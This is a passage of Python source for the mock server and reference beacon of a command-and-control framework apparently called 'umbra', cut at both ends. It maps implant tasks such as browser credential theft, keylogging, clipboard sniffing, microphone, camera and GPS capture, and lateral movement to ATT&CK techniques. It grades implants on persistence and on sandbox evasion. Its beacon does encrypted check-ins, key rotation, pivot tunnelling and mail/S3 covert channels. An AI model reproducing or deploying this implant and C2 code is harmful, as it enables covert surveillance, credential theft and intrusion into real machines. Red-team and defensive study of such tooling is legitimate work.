    ("T1555", "Credentials from Password Stores", "credential-access",
     ("browser.creds",)),
    ("T1557", "Adversary-in-the-Middle", "credential-access",
     ("phish.overlay",)),
    ("T1021", "Remote Services", "lateral-movement",
     ("wmi.exec", "smb.exec", "winrm.exec", "dcom.exec", "ssh.exec",
      "ldap.query")),
    ("T1005", "Data from Local System", "collection",
     ("cat", "download", "tail", "app.dump", "call.logs", "sms.dump",
      "contacts.dump")),
    ("T1115", "Clipboard Data", "collection",
     ("clipboard", "clipboard.watch", "clipboard.sniff")),
    ("T1056", "Input Capture", "collection", ("keylog", "keylog.file")),
    ("T1113", "Screen Capture", "collection",
     ("screenshot", "ui.screen", "screen.stream", "live.screen")),
    ("T1123", "Audio Capture", "collection", ("media.mic",)),
    ("T1125", "Video Capture", "collection", ("media.camera",)),
    ("T1430", "Location Tracking", "collection", ("gps.locate",)),
    ("T1119", "Automated Collection", "collection",
     ("triage", "forensics.report", "forensics.timeline")),
    ("T1090", "Proxy", "command-and-control",
     ("tunnel", "p2p", "session.open", "session.input",
      "session.close")),
    ("T1572", "Protocol Tunneling", "command-and-control", ("tunnel",)),
    ("T1105", "Ingress Tool Transfer", "command-and-control",
     ("upload", "update")),
]

# The kinds of the server itself: the tools of the watch are not the
# work of the adversary, and the wall neither counts them nor reports
# them as unmapped.
ATTACK_IGNORED = frozenset((
    "ping", "sleep", "exit", "decommission", "wipe.deadman",
    "hunt.scan", "canary.plant", "canary.check", "baseline.look",
    "host.guide", "evade.report", "hygiene.sleep",
))


def _smart_fold(query: str) -> bool:
    """How the needle matches: small letters match any casing, a
    capital means what it says."""
    return query == query.lower()


def _looks_text(raw: bytes) -> bool:
    """Whether the bytes are probably words: the box does not search
    what it cannot show, so screenshots stay unsearched."""
    if not raw:
        return False
    peek = raw[:512]
    odd = 0
    for byte in peek:
        if byte in (9, 10, 13) or 0x20 <= byte < 0x7F or byte >= 0x80:
            continue
        odd += 1
    return odd <= len(peek) // 16


def _snippet(text: str, needle: str, fold: bool,
             before: int = 48, after: int = 96) -> str:
    """The piece of the text around the first hit, one line, marked
    with an ellipsis where it was cut.  Empty when there is no hit."""
    text = text[:64 * 1024]
    if fold:
        at = text.lower().find(needle.lower())
    else:
        at = text.find(needle)
    if at < 0:
        return ""
    start = max(0, at - before)
    end = min(len(text), at + len(needle) + after)
    piece = " ".join(text[start:end].split())
    if not piece:
        return ""
    head = "…" if start > 0 else ""
    tail = "…" if end < len(text) else ""
    return head + piece + tail


def _rhythm_stats(agent_id: str, beats: List[float]) -> Optional[Dict[str, Any]]:
    """The shape of one host: the pauses between its check-ins, their
    spread, and a name for the shape — "young" when there is not
    enough of a window to say anything.

    Mirrors server/internal/rhythm/rhythm.go, so the shape the mock
    shows is the shape the real server counts.
    """
    if not beats:
        return None
    stats: Dict[str, Any] = {
        "agent_id": agent_id, "beats": len(beats), "shape": "young",
        "first": beats[0], "last": beats[-1], "interval_ms": 0,
    }
    if len(beats) < 4:
        return stats
    pauses = [max(0.0, beats[i] - beats[i - 1]) * 1000
              for i in range(1, len(beats))]
    mean = sum(pauses) / len(pauses)
    spread = (sum((gap - mean) ** 2 for gap in pauses) / len(pauses)) ** 0.5
    cv = spread / mean if mean > 0 else 0.0
    if cv < 0.05:
        shape = "a metronome"
    elif cv < 0.20:
        shape = "steady"
    elif cv < 0.50:
        shape = "breathing"
    else:
        shape = "wandering"
    stats.update({
        "interval_ms": int(mean), "spread_ms": int(spread),
        "shortest_ms": int(min(pauses)), "longest_ms": int(max(pauses)),
        "cv": int(cv * 1000),  # per-mille keeps the console honest
        "shape": shape,
        "eta": beats[-1] + mean / 1000,
    })
    return stats


def _looks_like_hash(value: str) -> bool:
    """Whether a value has the shape of a SHA-256 in hex."""
    if len(value) != 64:
        return False
    return all(c in "0123456789abcdefABCDEF" for c in value)


def _case_event_canonical(event: Dict[str, Any]) -> str:
    """The bytes of an event that the hash of the chain covers."""
    return "|".join([
        str(event.get("seq", 0)),
        str(event.get("at", "")),
        str(event.get("actor", "")),
        str(event.get("action", "")),
        str(event.get("artefact", "")),
        str(event.get("note", "")),
        str(event.get("prev", "")),
    ])


def _case_chain_hash(prev: str, event: Dict[str, Any]) -> str:
    """The hash of one event of the chain of custody."""
    raw = str(prev) + "|" + _case_event_canonical(event)
    return hashlib.sha256(raw.encode()).hexdigest()


def _case_append_event(case: Dict[str, Any], actor: str, action: str,
                       artefact: str, note: str) -> None:
    """Write one hand into the chain of custody of a case.

    The chain is append-only: the event is written once and read
    forever, and the previous hash of every event is the hash of the one
    before it.
    """
    prev = case.get("head", "")
    event = {
        "seq": len(case["events"]) + 1,
        "at": _now(),
        "actor": actor,
        "action": action,
        "artefact": artefact,
        "note": note,
        "prev": prev,
    }
    event["hash"] = _case_chain_hash(prev, event)
    case["events"].append(event)
    case["head"] = event["hash"]


def _case_verify(case: Dict[str, Any]) -> Tuple[bool, int, str]:
    """Check the chain of custody of a case.

    It returns whether the chain holds, the number of the first event
    that does not fit and the reason.  A case with a broken chain is
    still shown: hiding it would be the one thing worse than showing it.
    """
    prev = ""
    for event in case.get("events", []):
        if str(event.get("prev", "")) != prev:
            return False, int(event.get("seq", 0)), "the previous hash does not fit"
        want = _case_chain_hash(prev, event)
        if str(event.get("hash", "")) != want:
            return False, int(event.get("seq", 0)), "the hash of the event does not fit"
        prev = want
    if case.get("head") and case["head"] != prev:
        return False, len(case.get("events", [])), "the head of the chain does not fit"
    return True, 0, ""


def _baseline_find(registry: Dict[str, Dict[str, Any]], agent_id: str,
                   path: str) -> Optional[Dict[str, Any]]:
    """The entry of one watched path on one host, or None.

    The caller holds the lock of the registry.  The path is matched
    exactly: a look that lands on a path nobody watches is ignored,
    because the look may have been run against a baseline that was
    replaced.
    """
    for entry in registry.values():
        if entry.get("agent_id") == agent_id and entry.get("path") == path:
            return entry
    return None


def _approval_expire(request: Dict[str, Any]) -> None:
    """Mark a request stale when nobody decided it in time.

    The rule of the queue: a request that nobody decided is not a
    request any more, and it decides nothing.
    """
    if request.get("state") != "pending":
        return
    if not request.get("expires_at"):
        return
    if _now() <= int(request["expires_at"]):
        return
    request["state"] = "expired"
    request["note"] = "the request went stale before anybody decided it"


def _dossiers(agents: List[Dict[str, Any]],
              tasks: List[Dict[str, Any]],
              canaries: List[Dict[str, Any]],
              approvals: List[Dict[str, Any]],
              baselines: List[Dict[str, Any]] = None) -> List[Dict[str, Any]]:
    """The file of every host: what the server knows and what it did.

    The rules mirror the ones of server/internal/dossier: the work is
    counted, a broken thing is named, and what is missing is said as
    well.
    """
    baselines = baselines or []
    reports = _score_fleet(agents, tasks)
    by_agent = {str(r.get("agent_id", "")): r for r in reports}
    rows: List[Dict[str, Any]] = []
    for agent in agents:
        agent_id = str(agent.get("id", ""))
        report = by_agent.get(agent_id, {})
        mine = [t for t in tasks if str(t.get("agent_id", "")) == agent_id]
        done = sum(1 for t in mine if t.get("state") == "done")
        failed = sum(1 for t in mine if t.get("state") == "failed")
        # A task that ended without an answer -- cancelled, dead in the
        # queue, or out of time -- is not waiting for one.  The page that
        # counted it as waiting told an operator to hold a place open for
        # work that is never coming.
        stopped = sum(1 for t in mine
                      if t.get("state") in ("cancelled", "dead", "expired"))
        pending = len(mine) - done - failed - stopped
        kinds: Dict[str, int] = {}
        for task in mine:
            kind = str(task.get("kind", "") or "")
            if kind:
                kinds[kind] = kinds.get(kind, 0) + 1
        persist = [p for p in (agent.get("persist") or []) if isinstance(p, dict)]
        broken = sum(1 for p in persist if p.get("state") == "broken")
        posture = agent.get("posture") or {}
        posture_label = str(posture.get("label", "") or "") if isinstance(posture, dict) else ""
        mine_canaries = [c for c in canaries if str(c.get("agent_id", "")) == agent_id]
        mine_approvals = [a for a in approvals if str(a.get("agent_id", "")) == agent_id]
        mine_watches = [b for b in baselines if str(b.get("agent_id", "")) == agent_id]

        # The lines the operator reads first.
        summary: List[str] = []
        name = str(agent.get("host", "") or agent_id)
        state = str(agent.get("state", "") or "unknown")
        summary.append(
            f"{name} ({agent.get('os', '')}, {agent.get('arch', '')}) is {state}, "
            f"score {report.get('score', 0)} ({report.get('grade', 'unknown')})")
        if agent.get("last_seen"):
            summary.append(
                f"the host answered {int(agent.get('checkins', 0) or 0)} times, "
                f"the last one at {int(agent.get('last_seen', 0) or 0)}")
        if done or failed or pending or stopped:
            work = f"the work: {done} done, {failed} failed, {pending} waiting"
            if stopped:
                work += f", {stopped} stopped"
            summary.append(work)
            summary.append("the kinds of the work: " + _kinds_line(kinds))
        if stopped:
            summary.append(f"{stopped} tasks stopped before they answered")
        if broken:
            summary.append(f"{broken} persistence entries are broken")
        for canary in mine_canaries:
            if canary.get("state") == "changed":
                summary.append(f"the canary {canary.get('label', '')!r} was touched")
            if canary.get("state") == "missing":
                summary.append(f"the canary {canary.get('label', '')!r} is gone")
        for request in mine_approvals:
            if request.get("state") == "pending":
                summary.append(
                    f"the request {request.get('kind', '')!r} waits for a decision")

        # What the server does not know.
        gaps: List[str] = []
        if not agent.get("last_seen"):
            gaps.append("the host has never answered")
        if not agent.get("version"):
            gaps.append("the version of the implant is unknown")
        if not agent.get("user"):
            gaps.append("the account the implant runs as is unknown")
        if not mine:
            gaps.append("the server never ran a task on this host")
        if not posture_label:
            gaps.append(
                "the posture of the host is unknown: no evasion task has reported it")

        row: Dict[str, Any] = {
            "id": agent_id,
            "host": str(agent.get("host", "") or ""),
            "os": str(agent.get("os", "") or ""),
            "arch": str(agent.get("arch", "") or ""),
            "user": str(agent.get("user", "") or ""),
            "version": str(agent.get("version", "") or ""),
            "transport": str(agent.get("transport", "") or ""),
            "addr": str(agent.get("addr", "") or ""),
            "state": state,
            "checkins": int(agent.get("checkins", 0) or 0),
            "score": int(report.get("score", 0) or 0),
            "grade": str(report.get("grade", "") or ""),
            "parts": list(report.get("parts", []) or []),
            "tasks_done": done,
            "tasks_failed": failed,
            "tasks_pending": pending,
            "tasks_stopped": stopped,
            "persist": persist,
            "persist_broken": broken,
            "posture": posture_label,
            "canaries": mine_canaries,
            "approvals": mine_approvals,
            "watches": mine_watches,
            "kinds": kinds,
            "summary": summary,
            "gaps": gaps,
        }
        tags = agent.get("tags") or []
        if tags:
            row["tags"] = list(tags)
        if agent.get("first_seen"):
            row["first_seen"] = int(agent.get("first_seen"))
        if agent.get("last_seen"):
            row["last_seen"] = int(agent.get("last_seen"))
        if agent.get("impersonation"):
            row["impersonation"] = str(agent.get("impersonation"))
        rows.append(row)
    return rows


def _kinds_line(kinds: Dict[str, int]) -> str:
    """The histogram of the work as one line, the busiest kinds first."""
    if not kinds:
        return "none"
    names = sorted(kinds.items(), key=lambda item: (-item[1], item[0]))
    return ", ".join(f"{name} {count}" for name, count in names)


def _score_fleet(agents: List[Dict[str, Any]],
                 tasks: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """The health of every host, worst first.

    The rules mirror the ones of server/internal/health: reachability,
    cadence, capacity, persistence and posture.  Every part of the score
    carries the sentence that explains it, because a score an operator
    cannot explain is a score nobody acts on.
    """
    now = time.time()
    by_agent: Dict[str, Dict[str, int]] = {}
    for task in tasks:
        agent_id = str(task.get("agent_id", ""))
        state = str(task.get("state", ""))
        counters = by_agent.setdefault(agent_id, {"done": 0, "failed": 0,
                                                  "pending": 0})
        if state == "done":
            counters["done"] += 1
        elif state == "failed":
            counters["failed"] += 1
        elif state in ("queued", "delivered"):
            counters["pending"] += 1

    reports: List[Dict[str, Any]] = []
    for agent in agents:
        parts: List[Dict[str, Any]] = []
        notes: List[str] = []
        interval = int(agent.get("sleep", 0) or 0)
        jitter = int(agent.get("jitter", 0) or 0)
        last_seen = float(agent.get("last_seen", 0) or 0)
        silence = now - last_seen if last_seen else 0

        # ---- reachability
        never_seen = not last_seen
        gone = False
        if never_seen:
            parts.append({"name": "reachability", "weight": 30, "value": 0,
                          "note": "the host has never answered"})
            notes.append("the host has never checked in")
        elif agent.get("state") == "online" and silence < max(interval, 1) * 3:
            parts.append({"name": "reachability", "weight": 30, "value": 30,
                          "note": f"the host answered {int(silence)}s ago"})
        elif silence < max(interval, 1) * 10:
            parts.append({"name": "reachability", "weight": 30, "value": 12,
                          "note": f"the host has been quiet for {int(silence)}s"})
            notes.append(f"the host has been quiet for {int(silence)}s")
        else:
            gone = True
            parts.append({"name": "reachability", "weight": 30, "value": 0,
                          "note": f"the host has been quiet for {int(silence)}s"})
            notes.append(f"the host has been quiet for {int(silence)}s "
                         "and is probably lost")

        # ---- cadence
        if never_seen:
            parts.append({"name": "cadence", "weight": 15, "value": 0,
                          "note": "the host has never answered, so its cadence "
                                  "is unknown"})
        elif interval <= 0:
            parts.append({"name": "cadence", "weight": 15, "value": 10,
                          "note": "the interval of the host is unknown"})
        elif jitter > interval:
            parts.append({"name": "cadence", "weight": 15, "value": 5,
                          "note": f"the jitter ({jitter}s) is larger than the "
                                  f"interval ({interval}s)"})
            notes.append("the jitter of the host is larger than its interval")
        else:
            parts.append({"name": "cadence", "weight": 15, "value": 15,
                          "note": f"the host checks in every {interval}s "
                                  f"(+/- {jitter}s)"})

        # ---- capacity
        counters = by_agent.get(str(agent.get("id", "")), {"done": 0, "failed": 0,
                                                            "pending": 0})
        total = counters["done"] + counters["failed"]
        if never_seen:
            parts.append({"name": "capacity", "weight": 20, "value": 0,
                          "note": "the host has never answered, so its work "
                                  "is unknown"})
        elif total == 0:
            parts.append({"name": "capacity", "weight": 20, "value": 15,
                          "note": "the host has not run a task yet"})
        elif counters["failed"] > counters["done"]:
            parts.append({"name": "capacity", "weight": 20, "value": 2,
                          "note": f"{counters['failed']} of {total} tasks failed"})
            notes.append(f"{counters['failed']} of {total} tasks failed")
        elif counters["failed"] > 0:
            parts.append({"name": "capacity", "weight": 20, "value": 12,
                          "note": f"{counters['failed']} of {total} tasks failed"})
        else:
            parts.append({"name": "capacity", "weight": 20, "value": 20,
                          "note": f"{total} tasks, none failed"})
        if counters["pending"] > 20:
            notes.append(f"{counters['pending']} tasks are still queued on the host")

        # ---- persistence
        persist = agent.get("persist") or []
        broken = sum(1 for entry in persist
                     if isinstance(entry, dict) and entry.get("state") == "broken")
        if never_seen:
            parts.append({"name": "persistence", "weight": 20, "value": 0,
                          "note": "the host has never answered, so its "
                                  "persistence is unknown"})
        elif not persist:
            parts.append({"name": "persistence", "weight": 20, "value": 20,
                          "note": "nothing was installed on the host"})
        elif broken == 0:
            parts.append({"name": "persistence", "weight": 20, "value": 20,
                          "note": f"{len(persist)} entries, none broken"})
        elif broken >= len(persist):
            parts.append({"name": "persistence", "weight": 20, "value": 0,
                          "note": f"all {len(persist)} entries are broken"})
            notes.append("every persistence entry of the host is broken")
        else:
            value = 20 - (broken * 20) // len(persist)
            parts.append({"name": "persistence", "weight": 20, "value": value,
                          "note": f"{broken} of {len(persist)} entries are broken"})
            notes.append(f"{broken} of {len(persist)} persistence entries are broken")

        # ---- posture
        posture = agent.get("posture") or {}
        label = ""
        if isinstance(posture, dict):
            label = str(posture.get("label", "") or "")
        suspect = False
        if never_seen:
            parts.append({"name": "posture", "weight": 15, "value": 0,
                          "note": "the host has never answered, so its posture "
                                  "is unknown"})
        elif not label:
            parts.append({"name": "posture", "weight": 15, "value": 10,
                          "note": "the host did not report its posture"})
        elif any(word in label.lower() for word in ("virtual", "lab", "sandbox")):
            suspect = True
            parts.append({"name": "posture", "weight": 15, "value": 2,
                          "note": f"the host reports itself as {label!r}, so it "
                                  f"is not a host of the engagement"})
            notes.append(f"the host reports itself as {label!r}, so it is not "
                         "a host of the engagement")
        else:
            parts.append({"name": "posture", "weight": 15, "value": 15,
                          "note": f"the host reports itself as {label!r}"})

        score = sum(int(p["value"]) for p in parts)
        score = max(0, min(100, score))
        # A host that is not there cannot be a healthy host, whatever
        # its history says.
        if never_seen or gone:
            score = min(score, 24)
        # A host that reports itself as a laboratory machine is not a
        # host of the engagement at all, however well it works.
        if suspect:
            score = min(score, 24)
        if score >= 90:
            grade = "healthy"
        elif score >= 70:
            grade = "fair"
        elif score >= 40:
            grade = "poor"
        else:
            grade = "lost"
        if suspect:
            # The grade of a host that works perfectly and is not what
            # it claims to be is a grade of its own.
            grade = "suspect"
        reports.append({
            "agent_id": str(agent.get("id", "")),
            "score": score,
            "grade": grade,
            "parts": parts,
            "notes": notes,
            "interval": interval,
            "last_seen": int(last_seen),
        })

    reports.sort(key=lambda row: (row["score"], row["agent_id"]))
    return reports


def _forensic_task_kind(cmd: str) -> str:
    """The task kind of a forensics command.

    The operator thinks in verbs ("what is on this host", "wipe it"),
    and the implants think in the names of their own tasks.
    """
    return {
        "forensics.survey": "wipe.survey",
        "forensics.wipe": "wipe.run",
        "forensics.verify": "wipe.verify",
        "forensics.report": "forensics.report",
        "forensics.timeline": "forensics.timeline",
        "forensics.self": "wipe.self",
        "forensics.decommission": "decommission",
        "forensics.deadman": "wipe.deadman",
    }.get(cmd, "wipe.survey")


def _select_agents(agents: Dict[str, Any], args: Dict[str, Any]) -> List[Dict[str, Any]]:
    """The agents an operation applies to: the named ones, narrowed by the filter."""
    named = _string_list(args.get("agents")) or _string_list(args.get("ids"))
    out = []
    for rec in agents.values():
        if named and rec["id"] not in named:
            continue
        if not _agent_matches(rec, args):
            continue
        out.append(rec)
    return out


def _task_out(task: Dict[str, Any]) -> Dict[str, Any]:
    """Normalise a task record for the wire (bytes stay bytes, upk encodes them)."""
    out = dict(task)
    if isinstance(out.get("out"), (bytes, bytearray)):
        out["out"] = bytes(out["out"])
    return out


# The presence window and the claim lease: the same numbers as the Go hub.
#
# The presence of a console expires, and so does the claim a console holds:
# a console that crashed must not keep a task to itself.
PRESENCE_TTL = 90
CLAIM_LEASE = 120

# The queue of the mock server: the same limits as the Go hub.
BREAKER_THRESHOLD = 5
MAX_ATTEMPTS = 3

# The life of a request of the two-person rule: a request that nobody
# decides goes stale, and a stale request decides nothing.  The number is
# the one of server/internal/approval.
APPROVAL_TTL = 30 * 60

# The handshake version the fake agent speaks, and the module ABI it
# claims: the same numbers the Rust beacon and the Go server use.
HELLO_VERSION = wire.HELLO_VERSION
ABI_VERSION = wire.ABI_VERSION


def _expand_workflow_steps(steps: List[Any], params: Dict[str, str]) -> List[Dict[str, Any]]:
    """Fill the parameters of the steps of a workflow.

    The placeholders are {{name}}: the workflow says {{target}} and the
    operator gives the target when the workflow runs.
    """
    out: List[Dict[str, Any]] = []
    for raw in steps:
        if not isinstance(raw, dict):
            continue
        step: Dict[str, Any] = {}
        for key, value in raw.items():
            if isinstance(value, str):
                step[key] = _expand_params(value, params)
            elif isinstance(value, dict):
                step[key] = _expand_params_map(value, params)
            elif isinstance(value, list):
                step[key] = [_expand_params_map(item, params) if isinstance(item, dict)
                             else _expand_params(item, params) if isinstance(item, str)
                             else item for item in value]
            else:
                step[key] = value
        out.append(step)
    return out


def _expand_params_map(value: Dict[str, Any], params: Dict[str, str]) -> Dict[str, Any]:
    """Fill the parameters of a nested map."""
    out: Dict[str, Any] = {}
    for key, item in value.items():
        out[key] = _expand_params(item, params) if isinstance(item, str) else item
    return out


def _expand_params(text: str, params: Dict[str, str]) -> str:
    """Replace the {{name}} placeholders of a text."""
    if not text or not params:
        return text
    for name, value in params.items():
        text = text.replace("{{" + str(name) + "}}", str(value))
    return text


def _parse_mentions(text: str) -> List[str]:
    """The operators a chat line names with an @."""
    out: List[str] = []
    seen = set()
    for field in text.replace(",", " ").replace(".", " ").split():
        if not field.startswith("@") or len(field) < 2:
            continue
        name = field[1:].strip("!?;:()[]\"'*")
        if not name or name in seen:
            continue
        seen.add(name)
        out.append(name)
    return out


# Mirrors store.CHUNK_MAX / the Rust beacon's output budget: one transfer step
# never carries more than this, so it always fits in a single RESULT frame.
CHUNK_MAX = 900 * 1024
# Mirrors hub.maxEventOutput: events carry a preview, not the payload.
EVENT_OUTPUT_MAX = 4096


# ---------------------------------------------------------------------------
# reference agent (Python stand-in for the Rust beacon)
# ---------------------------------------------------------------------------
class FakeAgent(threading.Thread):
    """A minimal, well-behaved beacon used to develop without the Rust build."""

    def __init__(
        self,
        server: str,
        psk: bytes,
        agent_id: str = "",
        *,
        transport_meta: Optional[Dict[str, Any]] = None,
        execute_shell: bool = True,
        interval: float = 0.3,
        websocket: bool = False,
        peer_listen: str = "",
        peer_psk: Optional[bytes] = None,
        transport: str = "",
        mail_addr: str = "",
        pop3_addr: str = "",
        s3_addr: str = "",
        vpn_addr: str = "",
    ) -> None:
        super().__init__(daemon=True, name="mock-agent")
        self.server = server
        # The key the operator wrote: hex is decoded, exactly like the
        # implants do, so a beacon built with the text the server printed
        # talks to it.
        self.psk = decode_psk_bytes(psk)
        self.agent_id = agent_id or new_id("agent")
        # The address of the peer listener: where another beacon (or the
        # server) can dial in to carry a pivot through this host.
        self.peer_listen = peer_listen
        # The key of the peer listener.  It is the agent key by default; a
        # different one is how a broken peer link is simulated.
        self.peer_psk = peer_psk if peer_psk is not None else psk
        self.peer_address = ""
        # The WebSocket transport talks to the same server, but through an
        # HTTP upgrade instead of a raw socket.
        self.websocket = websocket
        # The transports without a connection: the mail transport and the
        # object transport.  Their addresses are the ones of the mock
        # server, which listens on ports of its own.
        self.transport = transport
        self.mail_addr = mail_addr
        self.pop3_addr = pop3_addr
        self.s3_addr = s3_addr
        # The endpoint of the layer-3 tunnel.  It is a socket of its own,
        # so it has an address of its own.
        self.vpn_addr = vpn_addr
        self.meta = transport_meta or {
            "host": "lab-host",
            # The transport the beacon speaks: it changes when the
            # operator gives the agent a different route.
            "transport": "ws" if websocket else "tcp",
            "os": sys.platform,
            "arch": "x86_64",
            "user": os.environ.get("USER", "lab"),
            "pid": os.getpid(),
            "integ": "medium",
            "ver": "py-ref",
            # The capability list travels in the handshake: the server
            # refuses to queue a task the agent cannot run.
            "caps": list(AGENT_CAPS),
        }
        self.execute_shell = execute_shell
        # When the fake agent started: the heartbeat carries the uptime.
        self.started = time.time()
        self.interval = interval
        self._stop = threading.Event()
        self.completed = threading.Event()
        self.sent_bye = False
        self.rekeys = 0
        self.cancelled_ids: List[str] = []
        # Control frames actually received (proves 0x18 is on the wire).
        self.cancels_received: List[str] = []
        # The last policy the server pushed (sleep, jitter, obfuscation).
        self.policy: Dict[str, Any] = {}
        # The route the server pushed: the transport this beacon speaks and
        # the order it may fall back in.
        self.route: Dict[str, Any] = {}
        # The interactive sessions the agent has open.
        self.sessions: Dict[str, Dict[str, Any]] = {}
        # What the operator installed on this host.  The desktop beacon
        # keeps it in a state file; the mock keeps it in memory, with the
        # same shape so the server sees one thing.
        self.persist: List[Dict[str, Any]] = []
        # The posture of the fake host and the settings of the evasion
        # engine: the schedule, the shaping and the kill switch.
        self.posture_name = "workstation"
        self.evade: Dict[str, Any] = {}
        # The account the fake implant is running as, when the operator made
        # it become somebody else.  It travels with the check-in, exactly
        # like the real implant does.
        self.impersonation: str = ""
        # The tripwires of the fake host.  The files are real files, so a
        # test that wants to see what happens when somebody else was on
        # the machine touches the file, and the check says so.
        self.canary_dir = os.path.join(
            os.environ.get("TMPDIR", "/tmp"), f"umbra-canary-{self.agent_id}")
        os.makedirs(self.canary_dir, exist_ok=True)
        self.canaries: Dict[str, Dict[str, Any]] = {}

    def stop(self) -> None:
        self._stop.set()
        peer = getattr(self, "vpn_peer", None)
        if peer is not None:
            peer.close()

    def run(self) -> None:
        if self.peer_listen:
            threading.Thread(target=self._peer_listener, args=(self.peer_listen,),
                             daemon=True).start()
        while not self._stop.is_set():
            try:
                if self.transport in ("smtp", "s3"):
                    self._batch_cycle()
                else:
                    self._cycle()
            except Exception:  # pragma: no cover - dev helper
                pass
            self._stop.wait(self.interval)

    # -- the peer link ---------------------------------------------------
    def _peer_listener(self, bind: str) -> None:
        """Wait for peer links and serve the pivot streams on them."""
        host, _, port = bind.rpartition(":")
        listener = socket.socket()
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            listener.bind((host or "127.0.0.1", int(port or 0)))
        except OSError:
            return
        listener.listen(8)
        listener.settimeout(0.5)
        bound = listener.getsockname()
        self.peer_address = f"{bound[0]}:{bound[1]}"
        # The address travels in the handshake: the server resolves the
        # path of a chained pivot from it.
        self.meta["p2p"] = self.peer_address
        while not self._stop.is_set():
            try:
                conn, _ = listener.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            threading.Thread(target=self._peer_serve, args=(conn,), daemon=True).start()

    def _peer_serve(self, conn: socket.socket) -> None:
        """Serve one peer link: the handshake, then the pivot streams.

        The peer link carries the same frames as the callback session, so
        the same relay serves it: the peer asks for a stream, the beacon
        connects to the target and moves the bytes.
        """
        try:
            stream = netio.Stream(conn, timeout=30)
            sess = peer.accept_peer(
                netio.SocketBytes(stream.sock), self.peer_psk, self.agent_id
            )
        except Exception:
            try:
                conn.close()
            except OSError:
                pass
            return
        gate = netio.SendGate(sess, stream)
        targets: Dict[str, socket.socket] = {}
        try:
            while not self._stop.is_set():
                msg_type, body = sess.decrypt_message(stream.recv_frame())
                if msg_type == wire.MsgType.TUNNEL_OPEN and str(body.get("op", "")) == "open":
                    stream_id = str(body.get("stream", ""))
                    target_host = str(body.get("host", ""))
                    target_port = int(body.get("port", 0) or 0)
                    threading.Thread(
                        target=self._tunnel_stream,
                        args=(gate, stream_id, target_host, target_port, targets),
                        daemon=True,
                    ).start()
                elif msg_type == wire.MsgType.TUNNEL_DATA:
                    target = targets.get(str(body.get("stream", "")))
                    if target is not None:
                        try:
                            target.sendall(bytes(body.get("data") or b""))
                        except OSError:
                            pass
                elif msg_type == wire.MsgType.TUNNEL_CLOSE:
                    target = targets.pop(str(body.get("stream", "")), None)
                    if target is not None:
                        try:
                            target.shutdown(socket.SHUT_RDWR)
                        except OSError:
                            pass
                        try:
                            target.close()
                        except OSError:
                            pass
                elif msg_type == wire.MsgType.REKEY:
                    # The peer rotates the keys: the seed travels with the
                    # frame.
                    seed = body.get("seed") or b""
                    if len(seed) != 32:
                        raise ValueError("malformed REKEY seed")
                    sess.apply_rekey(bytes(seed))
        except Exception:
            pass
        finally:
            stream.close()

    def _batch_cycle(self) -> None:
        """One cycle of a transport without a connection.

        The mail transport and the object transport deliver a batch of
        frames and take the answer out of it, so the cycle is the same as
        the one of the socket transports with another stream under it.
        """
        secret = batch_transports.agent_secret(self.psk, self.agent_id)
        if self.transport == "smtp":
            backend: Any = batch_transports.MailBackend(
                self.mail_addr, self.pop3_addr, self.agent_id, secret
            )
        else:
            backend = batch_transports.S3Backend(
                self.s3_addr, self.agent_id, secret
            )
        self._cycle(batch_transports.BatchStream(backend))

    def _cycle(self, stream: Any = None) -> None:
        if stream is None:
            host, _, port = self.server.rpartition(":")
            if self.websocket:
                client = ws.WebSocketClient(host, int(port), path="/ws", timeout=5)
                client.connect()
                stream = ws.WebSocketStream(client)
            else:
                sock = socket.create_connection((host, int(port)), timeout=5)
                stream = netio.Stream(sock, timeout=5)
        try:
            result = handshake.client_handshake(
                stream,
                psk=self.psk,
                role=crypto.ROLE_AGENT,
                ident=self.agent_id,
                meta=self.meta,
                version=HELLO_VERSION,
                caps=list(self.meta.get("caps") or []),
                implant_version=str(self.meta.get("ver", "") or ""),
                abi=ABI_VERSION,
                platform={
                    "os": str(self.meta.get("os", "") or ""),
                    "arch": str(self.meta.get("arch", "") or ""),
                    "family": str(self.meta.get("family", "") or ""),
                },
            )
            sess = result.session
            checkin: Dict[str, Any] = {"ts": _now(), "n": 0}
            if self.impersonation:
                checkin["impersonation"] = self.impersonation
                checkin["impersonation_session"] = 1
            stream.send_frame(sess.encrypt(wire.MsgType.CHECKIN, checkin))
            # A REKEY frame may precede the batch; it is sealed with the old key
            # set, so apply it and keep reading until TASK_BATCH arrives.
            batch: Dict[str, Any] = {}
            cancelled: set = set()
            for _ in range(8):
                msg_type, frame_body = sess.decrypt_message(stream.recv_frame())
                if msg_type == wire.MsgType.TASK_CANCEL:
                    task_id = str(frame_body.get("id", ""))
                    cancelled.add(task_id)
                    self.cancels_received.append(task_id)
                    continue
                if msg_type == wire.MsgType.REKEY:
                    seed = frame_body.get("seed", b"")
                    if not isinstance(seed, (bytes, bytearray)) or len(seed) != 32:
                        raise ValueError("malformed REKEY seed")
                    sess.apply_rekey(bytes(seed))
                    self.rekeys += 1
                    continue
                if msg_type == wire.MsgType.TASK_BATCH:
                    batch = frame_body
                    # The cadence travels with the batch: remember it so a
                    # test can prove the policy reached the beacon.
                    self.policy = {
                        "sleep": batch.get("sleep"),
                        "jitter": batch.get("jitter"),
                        "obf": batch.get("obf"),
                    }
                    # The route of the agent: the transport it speaks and
                    # the order it may fall back in.  The operator knows
                    # the network of the target; the beacon does not.
                    route = batch.get("route")
                    if isinstance(route, dict) and route.get("primary"):
                        self.route = {
                            "primary": str(route.get("primary")),
                            "fallback": [str(f) for f in route.get("fallback") or []],
                            "front": str(route.get("front") or ""),
                            "inspect": bool(route.get("inspect")),
                        }
                        # The transport changes with the next cycle: the
                        # beacon dials the road the operator named.
                        primary = self.route["primary"]
                        if primary == "smtp" and self.mail_addr:
                            self.transport = primary
                            self.websocket = False
                            self.meta["transport"] = primary
                        elif primary == "s3" and self.s3_addr:
                            self.transport = primary
                            self.websocket = False
                            self.meta["transport"] = primary
                        else:
                            self.websocket = primary == "ws"
                            self.meta["transport"] = "ws" if self.websocket else "tcp"
                    break
                return
            if not batch:
                return
            # The heartbeat: the small frame that says "still here, this
            # is what I am".  It is sent after the batch, because a frame
            # that is sent between the check-in and the batch would be
            # sealed with the old keys when the server has already
            # switched.
            stream.send_frame(sess.encrypt(wire.MsgType.HEARTBEAT, {
                "v": 1,
                "iver": str(self.meta.get("ver", "") or ""),
                "abi": ABI_VERSION,
                "busy": len(batch.get("tasks", []) or []),
                "up": int(time.time() - self.started),
            }))
            for task in batch.get("tasks", []):
